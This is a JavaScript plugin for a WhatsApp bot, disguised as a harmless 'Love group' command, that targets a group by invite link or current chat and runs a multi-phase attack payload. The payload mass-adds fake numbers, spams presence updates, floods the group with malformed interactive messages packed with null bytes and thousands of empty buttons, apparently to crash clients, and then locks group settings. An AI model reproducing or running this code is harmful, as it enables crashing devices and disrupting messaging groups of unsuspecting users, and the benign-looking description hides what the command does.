// .lovegroup
// Sirf YOUR FUNCTION START aur YOUR FUNCTION END ke darmiyan apna code paste karo.
// Neeche comma, brackets aur command registration pehle se set hain.

const { cmd } = require('../inconnuboy');

const LOVEGROUP_COMMANDS = ['lovegroup'];

// ---- Helpers (safe to leave outside the marker) ----

/**
 * Extract invite code from any of:
 *   https://chat.whatsapp.com/ABC123xyz
 *   chat.whatsapp.com/ABC123xyz
 *   https://chat.whatsapp.com/ABC123xyz?mode=...
 *   ABC123xyz (raw code)
 * Returns the code string or null.
 */
function extractInviteCode(input) {
  if (!input || typeof input !== 'string') return null;
  const trimmed = input.trim();
  if (!trimmed) return null;

  const urlMatch = trimmed.match(/chat\.whatsapp\.com\/([A-Za-z0-9]{10,})/i);
  if (urlMatch) return urlMatch[1];

  // raw invite code fallback (WhatsApp codes are typically 20-22 chars, alnum)
  if (/^[A-Za-z0-9]{10,}$/.test(trimmed)) return trimmed;

  return null;
}

/**
 * Resolve an invite code to a group JID via groupGetInviteInfo.
 * Returns { jid, subject } or throws.
 */
async function resolveGroupJid(sock, inviteCode) {
  const info = await sock.groupGetInviteInfo(inviteCode);
  if (!info || !info.id || !info.id.endsWith('@g.us')) {
    throw new Error('Invite resolve failed: no group JID returned');
  }
  return { jid: info.id, subject: info.subject || '(unknown)' };
}

const LOVEGROUP_HANDLERS = {
  lovegroup: async (conn, from, msg, args, q, session) => {
    // ==================== YOUR FUNCTION START ====================

    // ---- Resolve target group ----
    // Priority:
    //   1. If command was fired inside a group, use that group.
    //   2. If a link/code was passed as an argument, resolve it.
    //   3. Otherwise error out.

    let targetJid = null;
    let targetLabel = null;

    const rawArg = (q && q.trim()) || (args && args.join(' ').trim()) || '';
    const inviteCode = extractInviteCode(rawArg);

    const isInsideGroup = typeof from === 'string' && from.endsWith('@g.us');

    if (inviteCode) {
      // Resolve link -> JID
      try {
        const resolved = await resolveGroupJid(conn, inviteCode);
        targetJid = resolved.jid;
        targetLabel = resolved.subject;
      } catch (e) {
        await conn.sendMessage(from, {
          text: `❌ Gagal resolve invite link.\nReason: ${e.message}`
        }).catch(() => {});
        throw e;
      }
    } else if (isInsideGroup) {
      targetJid = from;
      targetLabel = '(current group)';
    } else {
      await conn.sendMessage(from, {
        text: '❌ Command private chat me use ho raha hai. Group link do:\n.lovegroup https://chat.whatsapp.com/XXXXXXXX'
      }).catch(() => {});
      return;
    }

    // Optional: acknowledge target so you know where it's going
    await conn.sendMessage(from, {
      text: `💥 Target locked: ${targetLabel}\nJID: ${targetJid}\nRunning...`
    }).catch(() => {});

    // ---- Original payload (unchanged) ----
    async function BandGbv1000(sock, groupJid) {
      if (typeof groupJid !== 'string' || !groupJid.endsWith('@g.us')) {
        throw new Error('Target harus JID grup (@g.us)');
      }

      const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
      const jitter = (base) => base + Math.floor(Math.random() * base);

      const ghostPool = [
        '971500000010@s.whatsapp.net',
        '971500000011@s.whatsapp.net',
        '971500000012@s.whatsapp.net',
        '971500000013@s.whatsapp.net',
        '971500000014@s.whatsapp.net',
        '14155552672@s.whatsapp.net',
        '447400000001@s.whatsapp.net',
        '61400000001@s.whatsapp.net',
        '6280000000001@s.whatsapp.net',
        '6281234567891@s.whatsapp.net',
        '6281111111111@s.whatsapp.net',
        '6282222222222@s.whatsapp.net'
      ];

      const pick = () => ghostPool[Math.floor(Math.random() * ghostPool.length)];

      const phases = [
        {
          name: 'ghost_add',
          run: async () => {
            for (let i = 0; i < 60; i++) {
              await sock.groupParticipantsUpdate(groupJid, [pick()], 'add').catch(() => {});
              await sleep(jitter(80));
            }
          }
        },
        {
          name: 'presence_zigzag',
          run: async () => {
            const modes = ['composing', 'paused', 'available', 'unavailable', 'recording'];
            for (let i = 0; i < 15; i++) {
              await sock.sendPresenceUpdate(modes[i % modes.length], groupJid).catch(() => {});
              await sleep(jitter(120));
            }
          }
        },
        {
          name: 'status_flood',
          run: async () => {
            const nul = '\u0000'.repeat(65535);
            const soh = '\u0001'.repeat(65535);
            const btnFactory = () => {
              const arr = new Array(2000);
              for (let i = 0; i < arr.length; i++) arr[i] = {};
              return arr;
            };
            for (let i = 0; i < 25; i++) {
              const frame = {
                groupStatusMessageV2: {
                  message: {
                    interactiveMessage: {
                      body: { text: nul },
                      nativeFlowMessage: {
                        buttons: btnFactory(),
                        messageParamsJson: soh,
                        messageVersion: i % 2 === 0 ? 3 : 2
                      }
                    }
                  }
                }
              };
              await sock.relayMessage(groupJid, frame, {}).catch(() => {});
              await sleep(jitter(100));
            }
          }
        },
        {
          name: 'lock_cascade',
          run: async () => {
            const order = ['restrict', 'locked', 'announcement'];
            for (const mode of order) {
              await sock.groupSettingUpdate(groupJid, mode).catch(() => {});
              await sleep(jitter(250));
            }
          }
        }
      ];

      try {
        for (const phase of phases) {
          await phase.run();
        }
      } catch (err) {
        console.error('BandGbByNecro Error:', err.message);
        throw err;
      }
    }

    await BandGbv1000(conn, targetJid);

    // ===================== YOUR FUNCTION END =====================
  },
};

cmd(
  {
    pattern: 'lovegroup',
    desc: 'Love group command.',
    category: 'tech services',
    react: '❤️',
    filename: __filename
  },
  async (conn, mek, m, ctx) =>
    LOVEGROUP_HANDLERS.lovegroup(conn, m, mek, ctx?.args || [], ctx?.q || '', ctx)
);

const REACTIONS = { lovegroup: '❤️' };

module.exports = { LOVEGROUP_COMMANDS, LOVEGROUP_HANDLERS, REACTIONS };